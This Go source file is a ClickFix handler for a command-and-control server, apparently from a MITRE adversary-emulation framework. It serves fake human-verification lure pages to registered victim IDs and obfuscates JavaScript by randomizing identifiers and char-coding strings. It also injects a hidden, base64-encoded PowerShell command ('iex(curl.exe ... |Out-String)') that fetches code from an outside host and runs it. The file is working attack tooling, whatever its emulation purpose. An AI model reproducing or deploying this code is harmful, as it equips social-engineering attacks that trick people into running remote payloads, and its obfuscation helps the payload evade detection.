package clickfix

import (
	"context"
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"net/http"
	"os"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"time"
	"golang.org/x/text/encoding/unicode"
	
	"attackevals.mitre-engenuity.org/control_server/config"
	"attackevals.mitre-engenuity.org/control_server/handlers/base_handler"
	"attackevals.mitre-engenuity.org/control_server/handlers/handler_util"
	"attackevals.mitre-engenuity.org/control_server/handlers/handler_manager"
	"attackevals.mitre-engenuity.org/control_server/sslcerts"
	
	"github.com/gorilla/mux"
)

const (
	SERVER_ERR_MSG = "Internal server error\n"
	SERVER_BAD_REQ_MSG = "Bad request\n"
	HANDLER_NAME = "clickfix"
)

var OBF_STR_REGEX = regexp.MustCompile(`OBF"(.+)"OBF`)

type ClickFixHandler struct {
	baseHandler *base_handler.BaseHandlerUtil
	wrappedFuncHandles *WrappedFuncHandles
	
	// to be initialized after init()
	server *http.Server
}

type WrappedFuncHandles struct {
	randBytesGetter handler_util.RandBytesGetter
}

// Factory method for creating the ClickFix handler
func ClickFixHandlerFactory(funcHandles *WrappedFuncHandles) *ClickFixHandler {
	baseHandler := base_handler.BaseHandlerFactory(HANDLER_NAME)

	return &ClickFixHandler{
		baseHandler: baseHandler,
		wrappedFuncHandles: funcHandles,
	}
}

// Creates and adds the ClickFix handler to the map of available C2 handlers.
func init() {
	// use production function wrappers
	wrappedFuncHandles := &WrappedFuncHandles{
		randBytesGetter: handler_util.GetRandomBytes,
	}
	handler_manager.RegisterAvailableHandler(ClickFixHandlerFactory(wrappedFuncHandles))
}

func (c *ClickFixHandler) GetName() string {
	return HANDLER_NAME
}

// StartHandler starts the C2 handler 
func (c *ClickFixHandler) StartHandler(restAddress string, configEntry config.HandlerConfigEntry) error {
	// process the information from the configuration entry and use it to initialize the remaining handler variables, if any
	
	// set the bind and REST API addresses for the base handler
	err := c.baseHandler.SetBindAddr(configEntry)
	if err != nil {
		return err
	}
	c.baseHandler.SetRestApiAddr(restAddress)
	c.baseHandler.HandlerLogInfo("Starting %s Handler to listen on %s", c.baseHandler.Name, c.baseHandler.BindAddr)
	
	// Determine if HTTPS enabled
	https, ok := configEntry["https"]
	var useHTTPS bool
	if !ok {
		useHTTPS = false
	}
	useHTTPS, _ = https.(bool)
	
	// initialize URL router
	urlRouter := mux.NewRouter()

	// bind HTTP routes to their functions
	urlRouter.HandleFunc("/{resource}", c.HandleResourceRequest).Methods("GET")
	
	c.server = &http.Server{
		Addr:         c.baseHandler.BindAddr,
		WriteTimeout: time.Second * 15,
		ReadTimeout:  time.Second * 15,
		IdleTimeout:  time.Second * 60,
		Handler:      urlRouter,
	}
	
	if useHTTPS {
		// Handle HTTPS configuration. Generates SSL cert if needed
		c.baseHandler.HandlerLogInfo("Configured to use HTTPS")
		certFileVal, ok := configEntry["cert_file"]
		if !ok {
			certFileVal = ""
		}
		certFile, _ := certFileVal.(string)
		keyFileVal, ok := configEntry["key_file"]
		if !ok {
			keyFileVal = ""
		}
		keyFile, _ := keyFileVal.(string)

		needToGenCert := sslcerts.CheckCert(certFile, keyFile)
		if needToGenCert {
			certFile, keyFile = sslcerts.GenerateSSLcert("clickfix", c.baseHandler.BindAddr)
		}
		c.baseHandler.HandlerLogInfo("%s HTTPS cert: %s.", HANDLER_NAME, certFile)
		c.baseHandler.HandlerLogInfo("%s HTTPS key: %s", HANDLER_NAME, keyFile)

		// start handler in goroutine so it doesn't block
		go func() {
			err := c.server.ListenAndServeTLS(certFile, keyFile)
			if err != nil && strings.TrimSpace(err.Error()) != "http: Server closed" {
				c.baseHandler.HandlerLogError("Failed to stop server: %s", err.Error())
			}
		}()
	} else {
		c.baseHandler.HandlerLogInfo("Configured to use HTTP")

		// start handler in goroutine so it doesn't block
		go func() {
			err := c.server.ListenAndServe()
			if err != nil && strings.TrimSpace(err.Error()) != "http: Server closed" {
				c.baseHandler.HandlerLogError("Failed to stop server: %s", err.Error())
			}
		}()
	}
	
	return nil
}

// StopHandler stops the C2 handler
func (c *ClickFixHandler) StopHandler() error {
	c.baseHandler.HandlerLogInfo("Stopping %s Handler", c.baseHandler.Name)
	emptyContext := context.Background()
	return c.server.Shutdown(emptyContext)
}

// Handles GET requests for ClickFix resources
func (c *ClickFixHandler) HandleResourceRequest(w http.ResponseWriter, r *http.Request) {
	var err error
	vars := mux.Vars(r)
	resource := strings.ReplaceAll(vars["resource"], "/", "")
	if len(resource) == 0 {
		c.baseHandler.HandlerLogError("No resource requested from %s", r.RemoteAddr)
		w.WriteHeader(http.StatusBadRequest)
		w.Write([]byte(SERVER_BAD_REQ_MSG))
		return
	}
	c.baseHandler.HandlerLogDebug("Resource %s requested from %s", resource, r.RemoteAddr)

	// index.php response will be a specific HTML page based on the victim ID length
	if resource == "index.php" {
		// Grab victim ID
		var victimId string
		for idParam := range r.URL.Query() {
			victimId = idParam
			c.baseHandler.HandlerLogInfo("Initiating ClickFix workflow for victim ID %s.", victimId)
			sessionData := map[string]string{"guid": victimId}
			err = c.baseHandler.RegisterNewImplant(victimId, sessionData)
			if err != nil {
				c.baseHandler.HandlerLogError("Failed to register session for ClickFix victim ID %s: %s", victimId, err.Error())
				w.WriteHeader(http.StatusInternalServerError)
				w.Write([]byte(SERVER_ERR_MSG))
				return
			}
			break
		}

		// Send primary iframe content
		if (len(victimId) == 8) {
			// Detections
			resource = "verification.html"
		} else {
			// Protections test
			resource = "human_verification.html"
		}
	}

	// Read in static resource to package and send
	resourceData, err := os.ReadFile("handlers/clickfix/static/" + resource)
	if err != nil {
		c.baseHandler.HandlerLogError("Failed to open resource file %s: %s", resource, err.Error())
		w.WriteHeader(http.StatusInternalServerError)
		w.Write([]byte(SERVER_ERR_MSG))
		return
	}

	// Obfuscate if the requested resource is JavaScript
	if strings.HasSuffix(resource, ".js") {
		obfuscated, err := ObfuscateJavascript(string(resourceData))
		if err != nil {
			c.baseHandler.HandlerLogError("Failed to obfuscate file %s: %s", resource, err.Error())
			w.WriteHeader(http.StatusInternalServerError)
			w.Write([]byte(SERVER_ERR_MSG))
			return
		}
		c.baseHandler.HandlerLogDebug("Obfuscated file %s", resource)
			
		resourceData = []byte(obfuscated)

		// Save obfuscated script locally for troubleshooting/debugging
		savedName := "obfuscated_" + time.Now().Format("20060102T150405") + "_" + resource
		savedPath := filepath.Join("handlers", "clickfix", "obfuscated", savedName)
		err = os.WriteFile(savedPath, resourceData, 0644)
    	if err != nil {
			c.baseHandler.HandlerLogError("Failed to save obfuscated file %s locally: %s", savedPath, err.Error())
			w.WriteHeader(http.StatusInternalServerError)
			w.Write([]byte(SERVER_ERR_MSG))
			return
		} else {
			c.baseHandler.HandlerLogDebug("Saved obfuscated file to %s", savedPath)
		}
	}

	w.Write(resourceData)
	return
}

// Generates a random token of the format _0x############ (random 6-byte hex string)
func GenerateRandomToken() (string, error) {
	bytes := make([]byte, 6)
	if _, err := rand.Read(bytes); err != nil {
		return "", err
	}
	return "_0x" + hex.EncodeToString(bytes), nil
}

// Obfuscate javascript data by generating random tokens, replacing placeholder values, removing comments/logging messages
func ObfuscateJavascript(filedata string) (string, error) {
	// Protections only: set encoded powershell command for ClickFix
	encoder := unicode.UTF16(unicode.LittleEndian, unicode.IgnoreBOM).NewEncoder()
	command := `iex(curl.exe -k "https://drgrantdigsitefindings.com/files/28173"|Out-String)`
	encoded_bytes, err := encoder.Bytes([]byte(command))
	if err != nil {
		return "", err
	}
	encoded_str := base64.StdEncoding.EncodeToString(encoded_bytes)
	command_to_replace := fmt.Sprintf("powershell -win hidden -nop -enc %s", encoded_str)
	filedata = strings.ReplaceAll(filedata, "COMMAND_PLACEHOLDER", command_to_replace)

	// Remove comments and console.log lines. Also obfuscate initial strings
	var filtered []string
	for _, part := range strings.Split(filedata, "\n") {
		trimmed := strings.TrimSpace(part)
		if !strings.HasPrefix(trimmed, "//") && !strings.HasPrefix(trimmed, "console.log") {
			// Convert initial strings to char code
			match := OBF_STR_REGEX.FindStringSubmatch(trimmed)
			for i, val := range match {
				if i != 0 {
					var charCodes []string
					for _, r := range val {
						charCodes = append(charCodes, strconv.Itoa(int(r)))
					}
					obfuscatedTerm := "String[FROMCHARCODE_STR_PLACEHOLDER](" + strings.Join(charCodes, ",") + ")"
					trimmed = strings.ReplaceAll(trimmed, match[0], obfuscatedTerm)
				}
			}
			filtered = append(filtered, trimmed)
		}
	}
	toReturn := strings.Join(filtered, "");

	// Replace tokens (function/variable names) with randomized ones
	generatedTokens := make(map[string]bool)
	tokensToRandomize := []string{
		"OBF_STRING_MAP",
		"GET_STR_PLACEHOLDER",
		"FROMCHARCODE_STR_PLACEHOLDER",
		"LETTER1",
		"LETTER2",
		"LETTER3",
		"LETTER4",
		"LETTER5",
		"LETTER6",
		"LETTER7",
		"LETTER8",
		"LETTER9",
		"LETTER10",
		"LETTER11",
		"NUMBER0",
		"NUMBER26",
		"NUMBER97",
		"FetchString_func",
		"VerifyOS_func",
		"FetchString_param",
		"VerifyBrowser_func",
		"VerifyBrowser_func_isedge",
		"VerifyBrowser_func_isfirefox",
		"VerifyBrowser_func_ischrome",
		"GenerateRandomString_func",
		"retRandomStr",
		"loop_ctr",
		"loopLimit",
		"CreateIframe_func",
		"IframeSrcVar",
		"ClickFixIframe",
		"ClearIframe_func",
		"iframeElement",
		"randomIdentifier",
		"additionalContentUrl",
		"delayMs",
		"copyToClipboard",
		"textToCopy",
		"sacrificialTextArea",
		"caughtError",
		"instructionsElem",
		"instructionTextToCopy",
	}
	for _, toRandomize := range tokensToRandomize {
		randomized, err := GenerateRandomToken()
		if err != nil {
			return "", nil
		}
		// Avoid duplications
		for generatedTokens[randomized] {
			randomized, err = GenerateRandomToken()
			if err != nil {
				return "", nil
			}
		}
		generatedTokens[randomized] = true
		toReturn = strings.ReplaceAll(toReturn, toRandomize, randomized)
	}

	return toReturn, nil
}
